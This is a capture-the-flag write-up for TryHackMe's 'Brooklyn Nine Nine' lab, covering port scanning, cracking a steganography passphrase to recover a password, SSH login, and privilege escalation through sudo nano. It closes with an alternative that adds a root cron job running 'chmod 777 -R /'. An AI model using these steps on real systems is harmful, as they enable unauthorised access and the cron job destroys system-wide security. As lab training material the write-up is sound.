# [Brooklyn Nine Nine](https://tryhackme.com/room/brooklynninenine)

## Enumeration

Let's see which ports are open using [`nmap`](https://nmap.org/).

```
nmap $IP -p- -T5 --verbose
```

```
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

Let's get some more detail:

```
nmap $IP -p 21,22,80 -sV
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Let's further enumerate on port 80 using [`gobuster`](https://github.com/OJ/gobuster):

```
gobuster dir -u $IP -w ~/.local/share/wordlists/dirb/common.txt -r
```

```
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
index.html           (Status: 200) [Size: 718]
server-status        (Status: 403) [Size: 279]
```

We couldn't find anything except `index.html`.

In my web browser, I'm greeted by a large image (a Brooklyn Nine-Nine poster), and some uninteresting text at the bottom.

Viewing the page source reveals a HTML comment, hinting that steganography was used. I download the image.

We haven't got a password from anywhere else. So, let's use [`stegseek`](https://github.com/RickdeJager/StegSeek) to brute force the password:

```
stegseek --crack ./brooklyn99.jpg ~/.local/share/wordlists/passwords/rockyou.txt
```

```
[i] Found passphrase: "     "
[i] Original filename: "note.txt".
[i] Extracting to "brooklyn99.jpg.out".
```

Let's take a look inside:

```
cat ./brooklyn99.jpg.out
```

```
Holts Password:
[password]

Enjoy!!`
```

## User flag

Let's try to `ssh` into the machine with the username 'holt' and the password found in the file:

```
Last login: Tue May 26 08:59:00 2020 from 10.10.10.18
holt@brookly_nine_nine:~$
```

We're successful. Let's find the user flag:

```
holt@brookly_nine_nine:~$ ls -al
total 48
drwxr-xr-x 6 holt holt 4096 May 26  2020 .
drwxr-xr-x 5 root root 4096 May 18  2020 ..
-rw------- 1 holt holt   18 May 26  2020 .bash_history
-rw-r--r-- 1 holt holt  220 May 17  2020 .bash_logout
-rw-r--r-- 1 holt holt 3771 May 17  2020 .bashrc
drwx------ 2 holt holt 4096 May 18  2020 .cache
drwx------ 3 holt holt 4096 May 18  2020 .gnupg
drwxrwxr-x 3 holt holt 4096 May 17  2020 .local
-rw-r--r-- 1 holt holt  807 May 17  2020 .profile
drwx------ 2 holt holt 4096 May 18  2020 .ssh
-rw------- 1 root root  110 May 18  2020 nano.save
-rw-rw-r-- 1 holt holt   33 May 17  2020 user.txt
holt@brookly_nine_nine:~$ cat user.txt
```

Inside `user.txt` is the user flag.

## Root flag

Now, we need to escalate our privileges to find the root flag. Let's start by checking which commands we can run as root, if any:

```
holt@brookly_nine_nine:~$ sudo -l
Matching Defaults entries for holt on brookly_nine_nine:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User holt may run the following commands on brookly_nine_nine:
    (ALL) NOPASSWD: /bin/nano
holt@brookly_nine_nine:~$
```

That is perfect. We can expect the root flag to be in `/root/root.txt`, so let's just take a look:

```
holt@brookly_nine_nine:~$ sudo nano /root/root.txt
```

Inside, we find the flag:

```
-- Creator : Fsociety2006 --
Congratulations in rooting Brooklyn Nine Nine
Here is the flag:

Enjoy!!
```

---

I also noticed that `cron` was running:

```
holt@brookly_nine_nine:~$ ps aux | grep cron
```

```
root       806  0.0  0.6  30104  2844 ?        Ss   22:12   0:00 /usr/sbin/cron -f
```

Therefore, we could also have added a cronjob to give all users access to all files on the system. That way, we could have navigated freely. See below:

```
holt@brookly_nine_nine:~$ sudo nano /etc/crontab
```

We can append this line:

```
* * * * * root chmod 777 -R /
```

It will execute our command as root. Now, we wait for permissions to arrive:

```
holt@brookly_nine_nine:~$ ls /root
ls: cannot open directory '/root': Permission denied
holt@brookly_nine_nine:~$ ls /root
root.txt
```

Now we inspect the flag:

```
holt@brookly_nine_nine:~$ cat /root/root.txt
-- Creator : Fsociety2006 --
Congratulations in rooting Brooklyn Nine Nine
Here is the flag:

Enjoy!!
```
